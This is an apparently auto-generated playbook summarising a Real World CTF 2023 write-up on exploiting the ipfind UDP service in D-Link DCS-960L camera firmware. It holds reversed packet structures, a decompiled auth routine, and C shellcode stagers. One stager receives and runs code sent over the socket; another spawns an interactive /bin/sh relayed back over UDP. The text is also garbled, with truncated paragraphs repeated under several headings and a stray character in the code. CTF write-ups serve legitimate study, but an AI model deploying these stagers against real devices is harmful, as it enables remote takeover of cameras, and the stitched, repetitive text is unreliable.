# pwn shellfind

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-12A16B3BA962297F`
> Repository: pwning/public-writeup
> Original path: rwctf2023/pwn_shellfind/README.md
> Source: https://github.com/pwning/public-writeup/blob/f335f8e27289ab8cc74a0bb76006b4c852e37af5/rwctf2023/pwn_shellfind/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: reverse_engineering

**Category:** `reverse_engineering`
**Subcategory:** `decompilation`
**Platform:** Rwctf 2023
**Difficulty:** 

## Description

Writeup by @nneonneo. ShellFind was a pwn challenge in Real World CTF 2023, with a score of 378 and total of six solves during the competition. We're provided with a server to connect to, as well as a firmware.bin file. When we connect to the provided server, it provides a UDP port for us to contact, and no additional information. Looking at the firmware.bin file in a hex editor, we can spy these strings at the end: 4588 20191128 1.9.0-2 DCS-960L fwpk This suggests that the file is a firmware image for the D-Link DCS-960L "HD 180° Panoramic Camera". Indeed, we can download the stock 1.09.02 firmware from the D-Link website, and confirm that it ends with the same strings. However, the stock f

## Concept

Writeup by @nneonneo. ShellFind was a pwn challenge in Real World CTF 2023, with a score of 378 and total of six solves during the competition. We're provided with a server to connect to, as well as a firmware.bin file. When we connect to the provided server, it provides a UDP port for us to contact, and no additional information. Looking at the firmware.bin file in a hex editor, we can spy these strings at the end: 4588 20191128 1.9.0-2 DCS-960L fwpk This suggests that the file is a firmware image for the D-Link DCS-960L "HD 180° Panoramic Camera". Indeed, we can download the stock 1.09.02 firmware from the D-Link website, and confirm that it ends with the same strings. However, the stock f

## Objective

Reproduce the documented solution for pwn shellfind and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Reversing ipfind
- Reversing ipfind (command 2)
- Reversing ipfind (command 3)
- Exploiting ipfind

## Tools

curl, wget, strings, file, binwalk, ghidra

## Phases

### analysis: Reversing ipfind

Opening ipfind in Ghidra and doing a bit of reversing, we find that it is a simple UDP server. It repeatedly reads a packet from the input and parses the first 29 bytes according to a structure like this: ipfind supports exactly two different packet types depending on the cmd field. cmd = 1 ("Discovery") requests cause the device to reply with a large UDP packet 0x21d bytes in size containing a wealth of information about the device - its name, model number, version number, various configuration

```c
struct header {
    char magic[4];      // must be "FIVI"
    uint32_t msg_id;    // arbitrary, echoed in the response
    uint8_t unk1;       // must be 10
    uint16_t cmd;       // 1 or 2
    uint16_t unk2;
    uint32_t ifaddr;    // ip address of the device, ignored in request
    uint8_t hwaddr[6];  // mac address of the device (must be ff ff ff ff ff ff for cmd=1 and the device's hardware address for cmd=2)
    uint16_t unk3;      // must be zero for cmd=1
    uint32_t paylen;    // must be zero for cmd=1 and 0x8e for cmd=2
} __attribute__((packed));
```

### analysis: Reversing ipfind (command 2)

Opening ipfind in Ghidra and doing a bit of reversing, we find that it is a simple UDP server. It repeatedly reads a packet from the input and parses the first 29 bytes according to a structure like this: ipfind supports exactly two different packet types depending on the cmd field. cmd = 1 ("Discovery") requests cause the device to reply with a large UDP packet 0x21d bytes in size containing a wealth of information about the device - its name, model number, version number, various configuration

```c
struct cmd2data {
    char b64_username[64];
    char b64_password[64];
    short net_type; // 0 = static, 1 = DHCP
    uint32_t ip;
    uint32_t mask;
    uint32_t gateway;
} __attribute__((packed));
```

### analysis: Reversing ipfind (command 3)

Opening ipfind in Ghidra and doing a bit of reversing, we find that it is a simple UDP server. It repeatedly reads a packet from the input and parses the first 29 bytes according to a structure like this: ipfind supports exactly two different packet types depending on the cmd field. cmd = 1 ("Discovery") requests cause the device to reply with a large UDP packet 0x21d bytes in size containing a wealth of information about the device - its name, model number, version number, various configuration

Documented artifact:
int decode_auth(byte *b64_username,byte *b64_password)
{
  int iVar1;
  int uVar2;
  char username [256];
  char password [256];
  char realpass [256];
  char realname [64];
  
  realname[0] = '\0';
  memset(realname + 1,0,0x3f);
  Base64decs(b64_username,username);
  Base64decs(b64_password,password);
  cfgRead("USER_ADMIN","Username1",realname);
  usrInit(0);
  iVar1 = usrGetGroup(username);
  uVar2 = usrGetPass(username,realpass,0x100);
  if (uVar2 == 1) {
    if (iVar1 == 0) {
      iVar1 = strcmp(realname,username);
      if (iVar1 == 0) {/
        iVar1 = strcmp(password,realpass);
        uVar2 = (int)(iVar1 != 0);
      }
    }
  }
  else {
    uVar2 = 0xffffffff;
  }
  usrFree();
  return uVar2;
}

### exploitation: Exploiting ipfind

Since this is a crappy IoT device with barely any security, there is no PIE and no canaries, and the stack is executable. Unfortunately, after several attempts to guess stack addresses on the remote server for shellcode execution, we concluded that ASLR was most likely enabled. Furthermore, since it's MIPS (fixed-width 32-bit instructions), the binary doesn't have great ROP gadgets. The binary imports system, so we considered ROPping to call system; although we got this to work, we found that we

Documented artifact:
00401694 8f bc 00 18       lw               gp,local_40(sp)
00401698 ae 02 00 04       sw               v0,0x4(s0)=>client_addr.sin_addr.s_addr
0040169c 8f 82 80 b8       lw               v0,-0x7f48(gp)=>->server_sockfd                          = 00413134
004016a0 8c 44 00 00       lw               a0,0x0(v0)=>server_sockfd                                = ??
004016a4 af b0 00 10       sw               s0=>client_addr,local_48(sp)
004016a8 24 02 00 10       li               v0,0x10
004016ac af a2 00 14       sw               v0,local_44(sp)
004016b0 27 a5 00 24       addiu            a1,sp,0x24
004016b4 24 06 00 1d       li               a2,0x1d
004016b8 8f 99 80 90       lw               t9,-0x7f70(gp)=>->::sendto                     = 00402940
004016bc 03 20 f8 09       jalr             t9=>::sendto
004016c0 00 00 38 21       _clear           a3

**Expected:** return into the main function's recvfrom loop so we can repeatedly exploit the server.

### exploitation: Exploiting ipfind (command 2)

Since this is a crappy IoT device with barely any security, there is no PIE and no canaries, and the stack is executable. Unfortunately, after several attempts to guess stack addresses on the remote server for shellcode execution, we concluded that ASLR was most likely enabled. Furthermore, since it's MIPS (fixed-width 32-bit instructions), the binary doesn't have great ROP gadgets. The binary imports system, so we considered ROPping to call system; although we got this to work, we found that we

```c
int main() {
    int *server_sockfd = (int *)0x413134;
    struct sockaddr *client_addr = (struct sockaddr *)0x413170;
    sendto(*server_sockfd, "OK", 2, 0, client_addr, 0x10);
    char buf[1400];
    socklen_t addrlen = 0x10;
    recvfrom(*server_sockfd, buf, sizeof(buf), 0, client_addr, &addrlen);
    void (*fn)(void) = (void (*)(void))buf;
    fn();
}
```

**Expected:** return into the main function's recvfrom loop so we can repeatedly exploit the server.

### exploitation: Exploiting ipfind (command 3)

Since this is a crappy IoT device with barely any security, there is no PIE and no canaries, and the stack is executable. Unfortunately, after several attempts to guess stack addresses on the remote server for shellcode execution, we concluded that ASLR was most likely enabled. Furthermore, since it's MIPS (fixed-width 32-bit instructions), the binary doesn't have great ROP gadgets. The binary imports system, so we considered ROPping to call system; although we got this to work, we found that we

```c
int main() {
    int *server_sockfd = (int *)0x413134;
    struct sockaddr *client_addr = (struct sockaddr *)0x413170;
    int si[2], so[2];
    pipe(si);
    pipe(so);
    if(!fork()) {
        dup2(si[0], 0);
        dup2(so[1], 1);
        dup2(so[1], 2);
        char *args[3];
        args[0] = "/bin/sh";
        args[1] = "-i";
        args[2] = NULL;
        execve("/bin/sh", args, NULL);
        exit(1);
    }
    char buf[1024];
    if(!fork()) {
        socklen_t addrlen = 0x10;
        while(1) {
            int sz = recvfrom(*server_sockfd, buf, sizeof(buf), 0, client_addr, &addrlen);
            if(sz >= 0) {
                write(si[1], buf, sz);
            } else {
                break;
            }
        }
    } else {
        while(1) {
            int sz = read(so[0], buf, sizeof(buf));
            if(sz >= 0) {
                sendto(*server_sockfd, buf, sz, 0, client_addr, 0x10);
            } else {
                break;
            }
        }
    }
}
```

**Expected:** return into the main function's recvfrom loop so we can repeatedly exploit the server.

## Source

- Repository: `pwning/public-writeup`
- Path: `rwctf2023/pwn_shellfind/README.md`
- Commit: `f335f8e27289ab8cc74a0bb76006b4c852e37af5`
- URL: https://github.com/pwning/public-writeup/blob/f335f8e27289ab8cc74a0bb76006b4c852e37af5/rwctf2023/pwn_shellfind/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
